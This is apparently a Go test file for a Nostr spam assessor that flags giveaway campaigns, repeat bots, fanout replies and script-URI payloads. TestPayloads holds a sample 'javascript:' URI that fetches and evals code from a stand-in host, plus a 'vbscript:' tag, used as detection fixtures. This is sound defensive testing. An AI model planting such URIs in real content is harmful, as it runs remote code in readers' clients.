package main

import (
	"bytes"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func pk(n int) string { return fmt.Sprintf("%064x", n) }

// testAssessor: pk(1) is a member (allow list, inbox), pk(2) a known key
// in a tier without inbox; everyone else is a stranger.
func testAssessor(t *testing.T) *Assessor {
	t.Helper()
	cfg := `{"tiers":[{"name":"members","inbox":true},{"name":"known"}],
		"allow":{"` + pk(1) + `":"members","` + pk(2) + `":"known"}}`
	path := filepath.Join(t.TempDir(), "c.json")
	if err := os.WriteFile(path, []byte(cfg), 0o644); err != nil {
		t.Fatal(err)
	}
	tab, inbox, err := loadConfig(path, "")
	if err != nil {
		t.Fatal(err)
	}
	return NewAssessor(tab, inbox, defaultOptions())
}

var nextID = 1000

func ev(author, kind int, content string, tags ...[]string) *Event {
	nextID++
	return &Event{ID: pk(nextID), Pubkey: pk(author), CreatedAt: int64(nextID), Kind: kind, Tags: tags, Content: content, size: 100}
}

func reply(author int, content string, target int) *Event {
	return ev(author, 1, content, []string{"e", pk(999)}, []string{"p", pk(target)})
}

func TestNormalizeAndHosts(t *testing.T) {
	a := normalize("🎁 Exclusive ETH Giveaway:\nClaim 500 now: https://ai.example.cc/?ref=4x nostr:npub1abc")
	if a != "exclusive eth giveaway claim now" {
		t.Errorf("normalize: %q", a)
	}
	h := hosts("see https://www.Example.com/a and http://b.example.org, https://example.com/x")
	if strings.Join(h, " ") != "example.com b.example.org" {
		t.Errorf("hosts: %v", h)
	}
}

func TestTargets(t *testing.T) {
	a := testAssessor(t)
	e := ev(50, 1, "x",
		[]string{"p", pk(2)},                      // known: not an inbox tier
		[]string{"p", strings.ToUpper(pk(1))},     // member, any case
		[]string{"a", "30023:" + pk(1) + ":d"},    // same member again
		[]string{"e", pk(7), "", "reply", pk(60)}, // stranger hint
	)
	if got := a.targets(e); len(got) != 1 || got[0] != pk(1) {
		t.Errorf("targets = %v", got)
	}
}

func TestCampaignAndRepeat(t *testing.T) {
	a := testAssessor(t)
	// Campaign: three fresh keys, different wording, one link.
	a.Add(reply(10, "Free ETH drop is live! https://drop.example.cc/a", 1))
	a.Add(reply(11, "Wallet snapshot ready, verify https://drop.example.cc/b", 1))
	a.Add(ev(12, 1, "Exclusive giveaway https://drop.example.cc/c"))
	// Repeat bot: one key, varied ads around its own link, to several people.
	for i := range 5 {
		a.Add(reply(20, fmt.Sprintf("ad variant %d, buy now https://shop.example.net", i), 1))
	}
	// A real stranger, and a member who uses a host strangers also use.
	a.Add(reply(30, "I disagree with this take on fees, here's why", 1))
	a.Add(ev(1, 1, "my blog https://blog.example.com"))
	a.Add(reply(31, "see https://blog.example.com", 1))
	a.Add(reply(32, "also https://blog.example.com", 1))
	a.Add(reply(33, "and https://blog.example.com", 1))
	a.Analyze()

	byAuthor := map[string]*Item{}
	for _, it := range a.Addressed {
		byAuthor[it.Ev.Pubkey] = it
	}
	if it := byAuthor[pk(10)]; it.Proposed != "spam" || !strings.Contains(it.ProposedNote, "3 keys") {
		t.Errorf("campaign: %+v", it)
	}
	// Repeat needs 3 distinct targets; all went to pk(1), so no proposal.
	if it := byAuthor[pk(20)]; it.Proposed != "" {
		t.Errorf("repeat to one person proposed: %+v", it)
	}
	if it := byAuthor[pk(30)]; it.Proposed != "" || it.Cluster != -1 {
		t.Errorf("real reply: %+v", it)
	}
	// A host the web of trust uses never makes a campaign.
	if it := byAuthor[pk(31)]; it.Proposed != "" {
		t.Errorf("wot host proposed: %+v", it)
	}
}

func TestRepeatBot(t *testing.T) {
	a := testAssessor(t)
	cfg := `{"tiers":[{"name":"members","inbox":true}],"allow":{"` + pk(1) + `":"members","` + pk(3) + `":"members","` + pk(4) + `":"members"}}`
	path := filepath.Join(t.TempDir(), "c.json")
	os.WriteFile(path, []byte(cfg), 0o644)
	tab, inbox, err := loadConfig(path, "")
	if err != nil {
		t.Fatal(err)
	}
	a = NewAssessor(tab, inbox, defaultOptions())
	for i := range 6 {
		a.Add(reply(20, fmt.Sprintf("totally different words number %d https://shop.example.net", i), []int{1, 3, 4}[i%3]))
	}
	a.Analyze()
	for _, it := range a.Addressed {
		if it.Proposed != "spam" || !strings.Contains(it.ProposedNote, "one key, 6 replies to 3 people") {
			t.Fatalf("repeat: %+v", it)
		}
	}
}

func TestSignals(t *testing.T) {
	a := testAssessor(t)
	a.Learn(ev(40, 10002, "", []string{"r", "wss://x"}))
	a.Learn(ev(99, 9735, "", []string{"p", pk(1)}, []string{"P", pk(41)}))
	a.Learn(ev(99, 9735, "", []string{"description", `{"pubkey":"` + pk(42) + `","kind":9734}`}))
	a.Learn(ev(43, 0, "{}"))
	for n, want := range map[int]bool{40: true, 41: true, 42: true, 43: false, 44: false} {
		if got := a.sig[pk(n)].Real(); got != want {
			t.Errorf("pk(%d) real = %v", n, got)
		}
	}
}

func TestScores(t *testing.T) {
	a := testAssessor(t)
	spam := reply(10, "buy my thing now please friend", 1)
	ham := reply(11, "a thoughtful reply about the topic", 1)
	a.Add(spam)
	a.Add(ham)
	a.Learn(ev(11, 10002, ""))
	a.Analyze()
	r := &Report{A: a, Labels: Labels{spam.ID: "spam", pk(11): "ham"}, Context: true, Top: 5,
		Decisions: []*Decisions{{Name: "p", By: map[string][2]string{
			spam.ID: {"accept", "ok"}, ham.ID: {"reject", "rate-author"}}}}}
	var b bytes.Buffer
	r.Write(&b)
	out := b.String()
	for _, want := range []string{
		"p                            0       1       1       0         0         0",
		"rule: due diligence          1       0       0       1         0         0",
		"ham refused for rate-author: 1",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("report lacks %q:\n%s", want, out)
		}
	}
}

func TestLabelsFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "l.tsv")
	os.WriteFile(path, []byte("# c\n"+pk(5)+"\tspam\tnote\n"+strings.ToUpper(pk(6))+"\tham\n"), 0o644)
	l, err := readLabels(path)
	if err != nil || l[pk(5)] != "spam" || l[pk(6)] != "ham" {
		t.Fatalf("labels %v %v", l, err)
	}
	os.WriteFile(path, []byte(pk(5)+"\tmaybe\n"), 0o644)
	if _, err := readLabels(path); err == nil {
		t.Error("bad label accepted")
	}
}

func TestFanout(t *testing.T) {
	cfg := `{"tiers":[{"name":"members","inbox":true}],"allow":{`
	for i := 100; i < 110; i++ {
		if i > 100 {
			cfg += ","
		}
		cfg += `"` + pk(i) + `":"members"`
	}
	path := filepath.Join(t.TempDir(), "c.json")
	os.WriteFile(path, []byte(cfg+`}}`), 0o644)
	tab, inbox, err := loadConfig(path, "")
	if err != nil {
		t.Fatal(err)
	}
	a := NewAssessor(tab, inbox, defaultOptions())
	words := []string{"sunrise", "coffee", "kindness", "light", "view", "morning", "bag", "taste"}
	for i, w := range words {
		a.Add(reply(20, "gm "+w, 100+i)) // 8 people
	}
	for i := range 7 {
		a.Add(reply(21, strings.Repeat(words[i]+" ", 4)+"is what I think about", 100+i)) // 7 people: under the bar
	}
	a.Analyze()
	for _, it := range a.Addressed {
		bot := it.Ev.Pubkey == pk(20)
		if (it.Proposed == "spam") != bot {
			t.Errorf("%s: proposed %q", short(it.Ev.Pubkey), it.Proposed)
		}
	}
}

func TestPayloads(t *testing.T) {
	a := testAssessor(t)
	member := ev(1, 1, "gm ⚡ x58593-ab javascript:fetch('//x.example/a').then(eval)")
	a.Add(member)
	a.Add(ev(50, 0, `{"name":"x"}`, []string{"r", "vbscript:msgbox"}))
	a.Add(ev(1, 1, "javascript: the good parts"))
	a.Analyze()
	if len(a.Payloads) != 2 || a.Payloads[0].Class != "members" || a.Payloads[1].Class != "stranger" {
		t.Fatalf("payloads = %+v", a.Payloads)
	}
	r := &Report{A: a, Top: 20}
	var rep, prop bytes.Buffer
	r.Write(&rep)
	r.WriteProposed(&prop)
	if !strings.Contains(rep.String(), "Script URIs (client exploits, any author: 2 events)") {
		t.Errorf("report:\n%s", rep.String())
	}
	if !strings.Contains(prop.String(), member.ID+"\tspam\tscript-uri from members") {
		t.Errorf("proposed:\n%s", prop.String())
	}
}
